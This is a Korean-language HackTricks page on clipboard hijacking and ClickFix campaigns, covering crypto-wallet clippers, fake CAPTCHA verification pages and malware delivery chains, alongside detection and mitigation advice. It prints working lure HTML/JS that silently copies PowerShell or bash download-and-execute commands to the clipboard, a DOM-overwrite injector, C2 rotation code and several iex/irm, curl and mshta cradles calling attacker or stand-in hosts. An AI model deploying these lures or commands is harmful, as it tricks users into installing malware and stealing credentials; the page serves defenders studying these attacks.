# <span class="translation-source-anchor" id="clipboard-hijacking-pastejacking-attacks"></span>클립보드 하이재킹(붙여넣기재킹) 공격

{{#include ../../banners/hacktricks-training.md}}

> “직접 복사하지 않은 것은 절대 붙여넣지 마세요.” – 오래됐지만 여전히 유효한 조언

## <span class="translation-source-anchor" id="overview"></span>개요

클립보드 하이재킹(일명 *붙여넣기재킹* )은 사용자가 명령어를 살펴보지 않고 습관적으로 복사해 붙여넣는 점을 악용합니다. 악성 웹 페이지(또는 Electron이나 데스크톱 앱과 같이 JavaScript를 실행할 수 있는 모든 환경)는 공격자가 제어하는 텍스트를 시스템 클립보드에 프로그래밍 방식으로 넣습니다. 피해자는 세심하게 꾸민 사회공학적 안내에 따라 **Win + R** (실행 대화 상자), **Win + X** (빠른 액세스/PowerShell)를 누르거나 터미널을 열어 클립보드 내용을 *붙여넣도록* 유도되며, 이때 임의의 명령이 즉시 실행됩니다.

**파일을 다운로드하거나 첨부 파일을 열지 않기** 때문에 이 기법은 첨부 파일, 매크로 또는 직접적인 명령 실행을 감시하는 대부분의 이메일 및 웹 콘텐츠 보안 제어를 우회합니다. 따라서 이 공격은 NetSupport RAT, Latrodectus 로더, Lumma Stealer와 같은 범용 악성코드 계열을 유포하는 피싱 캠페인에서 널리 사용됩니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="wallet-address-replacement-clippers"></span>지갑 주소를 바꿔치기하는 클리퍼

또 다른 **클립보드 하이재킹** 변종은 명령어를 전혀 붙여넣지 않습니다. 피해자가 **암호화폐 지갑 주소**를 복사할 때까지 기다렸다가, 붙여넣기 직전에 공격자가 제어하는 주소로 몰래 바꿉니다. 사용자가 주소의 처음과 끝 문자만 확인하는 경우가 많아 긴 지갑 주소 형식에서 특히 효과적입니다.<sup>[[8]](#references)</sup>

실제 공격에서 흔히 나타나는 특징:
- **가벼운 로더 + 중첩 페이로드**: 겉으로 보이는 앱이나 실행 파일은 합법적인 거래 또는 “수익” 도구처럼 보이지만, 실제 클리퍼는 번들 깊숙이 숨겨져 있습니다(예: 중첩된 Rust 페이로드를 실행하는 .NET 로더).
- **정규식 기반 바꿔치기**: 악성코드는 `bc1...`, `1...`, `3...`, `0x...`, `addr1...`, `DdzFF...`, `ltc...`, `T...`, `r...` 같은 문자열을 탐지하고, 일반적인 **Solana 주소와 유사한 44자** 문자열까지 공격자의 지갑 주소로 바꿉니다.
- **대규모 지갑 주소 로테이션**: 최신 Windows 샘플은 단일 고정 주소 대신 통화별로 **수천 개**의 대체 지갑 주소를 포함할 수 있어, 절도 건마다 지갑 평판이 소진되는 것을 줄입니다.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="windows-clipper-flow"></span>Windows 클리퍼 작동 흐름

흔히 사용되는 구현 방식은 **`AddClipboardFormatListener`** 에 등록된 숨겨진 창입니다. 클립보드가 갱신될 때마다 악성코드는 일반적으로 다음을 호출합니다:<sup>[[8]](#references)</sup>
- **`OpenClipboard`** → 현재 클립보드 데이터에 액세스합니다.
- **`GetClipboardData`** → 텍스트를 읽습니다.
- **`EmptyClipboard`** + **`SetClipboardData`** → 지갑 주소 문자열을 공격자의 값으로 바꿉니다.

클리퍼에서 흔히 볼 수 있는 기본 헌팅용 정규식:

```regex
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

영향을 미치는 데는 사용자 수준의 지속성만으로 충분합니다. 관찰된 패턴 중 하나는 다음과 같습니다:<sup>[[8]](#references)</sup>
- 페이로드를 **`%APPDATA%\silke\silke.exe`** 에 복사
- **Startup 폴더에 LNK 파일**을 `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` 아래에 생성합니다

탐지 아이디어:
- 클립보드 API를 지속적으로 호출하면서 `%APPDATA%` 및 사용자 **Startup** 폴더에 파일을 쓰는 프로세스.
- 새 LNK/실행 파일이 생성된 뒤 지갑 주소가 클립보드에 다시 기록되는 동작.
- 사용되지 않는 파일 여러 개와 중첩된 바이너리를 실행하는 작은 런처가 포함된 아카이브 또는 가짜 소프트웨어 번들.

### <span class="translation-source-anchor" id="macos-social-engineered-quarantine-removal--launchagent-persistence"></span>macOS의 사회공학적 격리 속성 제거 및 LaunchAgent 지속성

macOS에서 일부 캠페인은 **`unlocker.command`** 도우미 파일을 배포하고, Gatekeeper가 앱이 손상되었거나 확인되지 않은 개발자가 만든 앱이라고 알리면 피해자에게 마우스 오른쪽 버튼을 클릭해 → **열기**를 선택하라고 지시합니다. 스크립트는 격리 속성을 제거하고 근처에 있는 `.app`을 실행할 뿐입니다:<sup>[[8]](#references)</sup>

```bash
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

이는 Gatekeeper **익스플로잇이** 아니라, Gatekeeper의 판단이 `com.apple.quarantine` xattr에 달려 있다는 점을 악용하는 **사회공학적 격리 우회**입니다.<sup>[[8]](#references)</sup>

실행 후 클리퍼는 다음 항목을 기록해 현재 사용자 계정에서 지속성을 유지할 수 있습니다:<sup>[[8]](#references)</sup>
- **`~/launch.sh`** – 래퍼 스크립트
- **`~/Library/LaunchAgents/com.example..plist`** – `RunAtLoad` 및 `KeepAlive`가 설정된 LaunchAgent

유용한 방어 관점의 세부 사항으로, 일부 샘플은 약 30초마다 LaunchAgent와 래퍼를 다시 쓰는 **자가 복구 감시 프로세스**를 구현합니다. 실행 중인 프로세스를 **종료하지 않고** plist를 먼저 제거하면 악성코드가 즉시 다시 만들 수 있습니다.<sup>[[8]](#references)</sup> 안전한 정리 순서:
1. 실행 중인 클리퍼 프로세스를 종료합니다.
2. LaunchAgent plist를 언로드한 다음 삭제합니다.
3. `~/launch.sh`와 복사된 페이로드를 삭제합니다.

### <span class="translation-source-anchor" id="delivery-note-fake-reputation-as-a-force-multiplier"></span>배포 참고: 평판 조작을 통한 영향력 증폭

이 계열의 경우 악성코드 자체는 기술적으로 단순한 상태를 유지하면서도 **배포 계층**이 핵심 역할을 할 수 있습니다. 가짜 GitHub 스타/포크, SourceForge 리뷰/다운로드, YouTube 튜토리얼 댓글/조회수, 그리고 신뢰할 만해 보이는 VirusTotal 댓글/투표를 이용해 실행 전에 바이너리가 믿을 만한 것처럼 보이게 합니다.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="forced-copy-buttons-and-hidden-payloads-macos-one-liners"></span>강제 복사 버튼과 숨겨진 페이로드(macOS 한 줄 명령)

일부 macOS 정보 탈취 악성코드는 설치 사이트(예: Homebrew)를 복제하고, 사용자가 보이는 텍스트만 선택할 수 없도록 **“복사” 버튼을 반드시 사용하게 합니다** . 클립보드 항목에는 예상된 설치 명령과 덧붙여진 Base64 페이로드(예: `...; echo <b64> | base64 -d | sh`)가 포함되어 있어, 한 번 붙여넣으면 UI에서 추가 단계를 숨긴 채 두 항목이 모두 실행됩니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="javascript-proof-of-concept"></span>JavaScript 개념 증명

```html
<!-- Any user interaction (click) is enough to grant clipboard write permission in modern browsers -->
<button id="fix" onclick="copyPayload()">Fix the error</button>
<script>
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc <BASE64-PS1>`; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press  Win+R , paste and hit Enter to fix the problem.'));
}
</script>
```

이전 캠페인에서는 `document.execCommand('copy')`를 사용했고, 최근 캠페인에서는 비동기 **클립보드 API** (`navigator.clipboard.writeText`)를 사용합니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="the-clickfix--clearfake-flow"></span>ClickFix / ClearFake 흐름

1. 사용자가 타이포스쿼팅되었거나 침해된 사이트(예: `docusign.sa[.]com`)를 방문합니다.
2. 주입된 **ClearFake** JavaScript가 `unsecuredCopyToClipboard()` 헬퍼를 호출해 Base64로 인코딩된 PowerShell 한 줄 명령을 클립보드에 조용히 저장합니다.
3. HTML 안내문은 피해자에게 다음과 같이 지시합니다: *“**Win + R**을 누르고, 명령을 붙여넣은 다음 Enter를 눌러 문제를 해결하세요.”*
4. `powershell.exe`가 실행되어, 정상 실행 파일과 악성 DLL이 포함된 아카이브를 다운로드합니다(전형적인 DLL 사이드로딩).
5. 로더는 추가 단계를 복호화하고, 셸코드를 주입한 뒤 지속성을 설치합니다(예: 예약 작업). 궁극적으로 NetSupport RAT / Latrodectus / Lumma Stealer를 실행합니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="example-netsupport-rat-chain"></span>NetSupport RAT 감염 체인 예시

```powershell
powershell -nop -w hidden -enc <Base64>
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe             # Sideloads msvcp140.dll
```

* `jp2launcher.exe`(정상 Java WebStart)는 해당 디렉터리에서 `msvcp140.dll`을 찾습니다.
* 악성 DLL은 **GetProcAddress**를 사용해 API를 동적으로 확인하고, **curl.exe**를 통해 바이너리 두 개(`data_3.bin`, `data_4.bin`)를 다운로드한 뒤, 롤링 XOR 키 `"https://google.com/"`를 사용해 복호화하고 최종 셸코드를 주입한 다음 **client32.exe** (NetSupport RAT)의 압축을 풀어 `C:\ProgramData\SecurityCheck_v1\`에 저장합니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="latrodectus-loader"></span>Latrodectus 로더

```
powershell -nop -enc <Base64>  # Cloud Identificator: 2031
```

1. **curl.exe**로 `la.txt`를 다운로드합니다.
2. **cscript.exe**에서 JScript 다운로더를 실행합니다.
3. MSI 페이로드를 가져와 → 서명된 애플리케이션 옆에 `libcef.dll`을 배치하고 → DLL 사이드로딩 → 셸코드 → Latrodectus로 이어집니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="lumma-stealer-via-mshta"></span>MSHTA를 통한 Lumma Stealer

```
mshta https://iplogger.co/xxxx =+\\xxx
```

**mshta** 호출은 숨겨진 PowerShell 스크립트를 실행해 `PartyContinued.exe`를 가져오고, `Boat.pst`(CAB)의 압축을 풉니다. `AutoIt3.exe`를 `extrac32` 및 파일 연결을 통해 재구성하고, 마지막으로 브라우저 자격 증명을 `sumeriavgv.digital`로 유출하는 `.a3x` 스크립트를 실행합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="clickfix-clipboard--powershell--js-eval--startup-lnk-with-rotating-c2-purehvnc"></span>ClickFix: 클립보드 → PowerShell → JS eval → 회전하는 C2를 사용하는 시작 프로그램 LNK(PureHVNC)

일부 ClickFix 캠페인은 파일 다운로드를 아예 생략하고, 피해자에게 WSH를 통해 JavaScript를 가져와 실행하고 지속성을 확보한 뒤 매일 C2를 바꾸는 한 줄 명령을 붙여넣도록 지시합니다. 관찰된 감염 체인 예시:<sup>[[3]](#references)</sup>

```powershell
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new 
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

주요 특징
- 일상적인 검사를 피하기 위해 실행 시점에 난독화된 URL을 역순으로 복원합니다.
- JavaScript는 시작 프로그램 LNK(WScript/CScript)를 통해 지속성을 확보하고, 현재 날짜를 기준으로 C2를 선택해 도메인을 빠르게 순환합니다.<sup>[[3]](#references)</sup>

날짜에 따라 C2를 바꾸는 데 사용되는 최소한의 JS 코드 조각:<sup>[[3]](#references)</sup>
```js
function getURL() {
    var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
    var current_datetime = new Date().getTime();
    var no_days = getDaysDiff(0, current_datetime);
    return 'https://'
        + getListElement(C2_domain_list, no_days)
        + '/Y/?t=' + current_datetime
        + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

다음 단계에서는 일반적으로 지속성을 확보하고 RAT(예: PureHVNC)를 가져오는 로더를 배포합니다. 이 로더는 하드코딩된 인증서에 TLS를 고정하고 트래픽을 청크 단위로 나누는 경우가 많습니다.<sup>[[3]](#references)</sup>

이 변종에 특화된 탐지 아이디어
- 프로세스 트리: `explorer.exe` → `powershell.exe -c` → `wscript.exe <temp>\a.js` (또는 `cscript.exe`).
- 시작 프로그램 아티팩트: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup`의 LNK가 `%TEMP%`/`%APPDATA%` 아래 JS 경로를 사용해 WScript/CScript를 실행합니다.
- `.split('').reverse().join('')` 또는 `eval(a.responseText)`가 포함된 레지스트리/RunMRU 및 명령줄 텔레메트리.
- 긴 명령줄을 사용하지 않고 긴 스크립트를 전달하기 위해, 큰 stdin 페이로드를 포함한 `powershell -NoProfile -NonInteractive -Command -`를 반복 실행합니다.
- 이후 `regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\<name>.dll"`와 같은 LOLBin을 실행하는 예약 작업으로, 업데이터처럼 보이는 작업/경로를 사용합니다(예: `\GoogleSystem\GoogleUpdater`).

위협 헌팅
- `.../Y/?t=<epoch>&v=5&p=<encoded_user_pc_firstinfection>` 패턴이 적용된, 매일 바뀌는 C2 호스트 이름과 URL.
- 클립보드 쓰기 이벤트 이후 Win+R로 붙여넣기가 발생하고 곧바로 `powershell.exe`가 실행되는지 상관 분석합니다.

블루팀은 클립보드, 프로세스 생성 및 레지스트리 텔레메트리를 결합해 붙여넣기 하이재킹 악용을 정확히 찾아낼 수 있습니다:

* Windows 레지스트리: `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`에는 **Win + R** 명령 기록이 저장됩니다. 비정상적인 Base64/난독화 항목을 찾으세요.
* 보안 이벤트 ID **4688** (프로세스 생성)에서 `ParentImage` == `explorer.exe`이고 `NewProcessName`이 { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` }인 경우.
* 의심스러운 4688 이벤트 직전에 `%LocalAppData%\Microsoft\Windows\WinX\` 또는 임시 폴더에 파일이 생성된 이벤트 ID **4663** .
* EDR 클립보드 센서(사용 가능한 경우): `Clipboard Write` 직후 새 PowerShell 프로세스가 생성되는지 상관 분석합니다.

## <span class="translation-source-anchor" id="iuam-style-verification-pages-clickfix-generator-clipboard-copy-to-console--os-aware-payloads"></span>IUAM 스타일 검증 페이지(ClickFix Generator): 클립보드에서 콘솔로 복사 + OS 인식 페이로드

최근 캠페인에서는 가짜 CDN/브라우저 검증 페이지(“잠시만 기다려 주세요…”, IUAM 스타일)를 대량으로 만들어, 사용자가 클립보드에서 OS별 명령을 복사해 기본 콘솔에 붙여넣도록 유도합니다. 이를 통해 브라우저 샌드박스 외부에서 실행되며 Windows와 macOS 모두에서 작동합니다.<sup>[[4]](#references)</sup>

빌더로 생성된 페이지의 주요 특징
- `navigator.userAgent`를 통해 OS를 감지하고 페이로드를 맞춤 설정합니다(Windows PowerShell/CMD 대 macOS Terminal). 지원되지 않는 OS에서는 선택적으로 미끼/아무 작업도 하지 않는 코드를 표시해 속임수를 유지합니다.
- 체크박스/복사와 같은 무해한 UI 동작 시 클립보드에 자동으로 복사합니다. 화면에 표시된 텍스트는 클립보드 내용과 다를 수 있습니다.
- 모바일 차단 및 단계별 안내 팝오버: Windows → Win+R→붙여넣기→Enter; macOS → Terminal 열기→붙여넣기→Enter.
- 선택적 난독화 및 단일 파일 인젝터를 사용해 침해된 사이트의 DOM을 Tailwind 스타일 검증 UI로 덮어씁니다(새 도메인 등록이 필요하지 않음).<sup>[[4]](#references)</sup>

예: 클립보드 불일치 + OS 인식 분기
```html
<div class="space-y-2">
  <label class="inline-flex items-center space-x-2">
    <input id="chk" type="checkbox" class="accent-blue-600"> <span>I am human</span>
  </label>
  <div id="tip" class="text-xs text-gray-500">If the copy fails, click the checkbox again.</div>
</div>
<script>
const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok';            // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}

document.getElementById('chk').addEventListener('click', copyReal);
</script>
```

macOS에서 최초 실행의 지속성 유지
- 터미널을 닫은 뒤에도 실행이 계속되도록 `nohup bash -lc '<fetch | base64 -d | bash>' >/dev/null 2>&1 &`를 사용해 눈에 띄는 아티팩트를 줄입니다.<sup>[[4]](#references)</sup>

침해된 사이트에서 페이지를 즉시 탈취
```html
<script>
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html;                 // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com';                     // apply Tailwind styles
  document.head.appendChild(s);
})();
</script>
```

IUAM 스타일 미끼에 특화된 탐지 및 헌팅 아이디어
- 웹: 클립보드 API를 인증 위젯에 연결하는 페이지, 표시된 텍스트와 클립보드 페이로드 간 불일치, 의심스러운 상황에서의 `navigator.userAgent` 분기 처리, Tailwind 및 단일 페이지 교체.
- Windows 엔드포인트: 브라우저 상호작용 직후의 `explorer.exe` → `powershell.exe`/`cmd.exe`; `%TEMP%`에서 실행되는 배치/MSI 설치 프로그램.
- macOS 엔드포인트: 브라우저 이벤트 전후로 Terminal/iTerm이 `bash`/`curl`/`base64 -d`를 실행하고 `nohup`을 사용함; 터미널을 닫은 뒤에도 백그라운드 작업이 계속 실행됨.
- `RunMRU`의 Win+R 기록 및 클립보드 쓰기 작업을 이후의 콘솔 프로세스 생성과 연관 지으세요.

관련 기법은 다음 항목도 참조하세요

{{#ref}}
clone-a-website.md
{{#endref}}

{{#ref}}
homograph-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="2026-fake-captcha--clickfix-evolutions-clearfake-scarlet-goldfinch"></span>2026년 가짜 CAPTCHA/ClickFix의 진화(ClearFake, Scarlet Goldfinch)

- ClearFake는 계속해서 WordPress 사이트를 침해하고 외부 호스트(Cloudflare Workers, GitHub/jsDelivr)를 연계하는 로더 JavaScript를 삽입하며, 블록체인 “etherhiding” 호출도 사용합니다(예: Binance Smart Chain API 엔드포인트(예: `bsc-testnet.drpc[.]org`)로 보내는 POST 요청). 이를 통해 최신 미끼 로직을 가져옵니다. 최근 오버레이는 다운로드 대신 사용자가 한 줄 명령을 복사/붙여넣도록 지시하는 가짜 CAPTCHA를 주로 사용합니다(T1204.004).<sup>[[6]](#references)</sup>
- 초기 실행을 서명된 스크립트 호스트/LOLBAS에 맡기는 사례가 늘고 있습니다. 2026년 1월 체인에서는 이전에 사용하던 `mshta` 대신 기본 제공되는 `SyncAppvPublishingServer.vbs`를 `WScript.exe`로 실행하고, 별칭/와일드카드를 사용한 PowerShell 유사 인수를 전달해 원격 콘텐츠를 가져왔습니다:<sup>[[6]](#references)</sup>

```cmd
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

  - `SyncAppvPublishingServer.vbs`는 서명된 스크립트이며 일반적으로 App-V에서 사용됩니다. 이를 `WScript.exe`와 특이한 인수(`gal`/`gcm` 별칭, 와일드카드가 포함된 cmdlet, jsDelivr URL)와 함께 사용하면 ClearFake의 신뢰도 높은 LOLBAS 단계가 됩니다.<sup>[[6]](#references)</sup>
- 2026년 2월, 가짜 CAPTCHA 페이로드는 순수 PowerShell 다운로드 크래들 방식으로 다시 전환되었습니다. 실제 사례 두 가지:<sup>[[6]](#references)</sup>

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

  - 첫 번째 체인은 메모리 내에서 실행되는 `iex(irm ...)` 가져오기 도구입니다. 두 번째는 `WinHttp.WinHttpRequest.5.1`을 통해 스테이징하고, 임시 `.ps1` 파일을 쓴 다음, 숨겨진 창에서 `-ep bypass`를 사용해 실행합니다.<sup>[[6]](#references)</sup>

이 변종을 위한 탐지/헌팅 팁
- 프로세스 계보: 브라우저 → `explorer.exe` → 클립보드 쓰기/Win+R 직후의 `wscript.exe ...SyncAppvPublishingServer.vbs` 또는 PowerShell 크래들.
- 명령줄 키워드: `SyncAppvPublishingServer.vbs`, `WinHttp.WinHttpRequest.5.1`, `-UseBasicParsing`, `%TEMP%\FVL.ps1`, jsDelivr/GitHub/Cloudflare Worker 도메인 또는 원시 IP를 사용하는 `iex(irm ...)` 패턴.
- 네트워크: 웹 탐색 직후 스크립트 호스트/PowerShell에서 CDN 워커 호스트 또는 블록체인 RPC 엔드포인트로 아웃바운드 연결이 발생함.
- 파일/레지스트리: `%TEMP%` 아래에 임시 `.ps1` 파일이 생성되고 이러한 한 줄 명령이 포함된 RunMRU 항목이 생기는지 확인하세요. 외부 URL이나 난독화된 별칭 문자열을 사용해 실행되는 서명된 스크립트 LOLBAS(WScript/cscript/mshta)는 차단하거나 경고하세요.

## <span class="translation-source-anchor" id="june-2026-clickfix-tradecraft-paste-telemetry-fake-verification-comments-and-lolbin-chaining"></span>2026년 6월 ClickFix 기법: 붙여넣기 텔레메트리, 가짜 인증 주석, LOLBin 연쇄 실행

최근 Red Canary 텔레메트리에 따르면, 일관된 지표는 **특정 명령 하나**가 아니라 **사용자가 직접 붙여넣고 실행하는 행위**, **신뢰할 수 있는 인터프리터/LOLBins**, **난독화된 플래그**, **원격 콘텐츠 가져오기**, 그리고 **즉각적인 실행**의 조합입니다.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="notable-operator-patterns"></span>주목할 만한 공격자 패턴

- **붙여넣기 확인 텔레메트리**: 일부 페이로드는 실제 단계에 앞서 `curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted`를 호출합니다. 이를 통해 창을 짧고 눈에 띄지 않게 유지하면서 사용자 상호작용을 확인합니다.
- **가짜 인증 댓글**: PowerShell 한 줄 명령은 `# Security check ✔️ I'm not a robot Verification ID: 138105` 같은 문자열을 덧붙여, Run / `cmd.exe` / PowerShell 기록에 붙여넣은 뒤에도 해당 명령이 CAPTCHA와 관련된 것처럼 보이게 할 수 있습니다.
- **동적 URL 재구성**: `iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))`는 명령줄에 고정 URL을 남기지 않으면서 메모리에서 다운로드 및 실행을 수행합니다.
- **위장된 설치 프로그램 실행**: `"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q`는 비정상적인 대소문자와 유니코드처럼 보이는 문자를 플래그에 사용해 허술한 탐지를 우회하면서도 `msiexec.exe`처럼 보이게 합니다.
- **캐럿 이스케이프 LOLBin 체인**: `cmd.exe`는 `^` 이스케이프를 사용해 키워드를 숨기고(`s^t^a^r^t`, `^c^u^r^l^`, `^m^s^h^t^a^`), 중첩 셸을 최소화된 상태로 시작하며, 공격자 콘텐츠를 `.pdf` 같은 무해해 보이는 확장자로 저장한 다음, `mshta`를 통해 실행합니다.<sup>[[7]](#references)</sup>
## <span class="translation-source-anchor" id="mitigations"></span>완화 방법

1. 브라우저 보안 강화 – 클립보드 쓰기 권한(`dom.events.asyncClipboard.clipboardItem` 등)을 비활성화하거나 사용자 동작이 있을 때만 허용합니다.
2. 보안 인식 제고 – 사용자가 민감한 명령을 *직접 입력*하거나 먼저 텍스트 편집기에 붙여넣도록 교육합니다.
3. PowerShell 제한된 언어 모드 / 실행 정책 + 애플리케이션 제어를 사용해 임의의 한 줄 명령을 차단합니다.
4. 네트워크 제어 – 알려진 페이스트재킹 및 악성코드 C2 도메인으로 향하는 아웃바운드 요청을 차단합니다.

## <span class="translation-source-anchor" id="related-tricks"></span>관련 기법

* **Discord 초대 링크 탈취**는 사용자를 악성 서버로 유인한 뒤 동일한 ClickFix 접근 방식을 악용하는 경우가 많습니다:
  
{{#ref}}
  discord-invite-hijacking.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [클릭을 바로잡다: ClickFix 공격 벡터 방지](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/)
- [2] [Pastejacking 개념 증명 – GitHub](https://github.com/dxa4481/Pastejacking)
- [3] [Check Point Research – 순수한 장막 아래: RAT에서 빌더, 코더까지](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [4] [ClickFix 공장: IUAM ClickFix 생성기 최초 공개](https://unit42.paloaltonetworks.com/clickfix-generator-first-of-its-kind/)
- [5] [2025년, 인포스틸러의 해](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [6] [Red Canary – 인텔리전스 인사이트: 2026년 2월](https://redcanary.com/blog/threat-intelligence/intelligence-insights-february-2026/)
- [7] [Red Canary – 인텔리전스 인사이트: 2026년 6월](https://redcanary.com/blog/threat-intelligence/intelligence-insights-june-2026/)
- [8] [Check Point Research – 별에서 추천으로: 암호화폐 클립보드 탈취범을 부추기는 가짜 평판](https://research.checkpoint.com/2026/from-stars-to-upvotes-fake-reputation-fueling-a-crypto-clipboard-hijacker/)

{{#include ../../banners/hacktricks-training.md}}
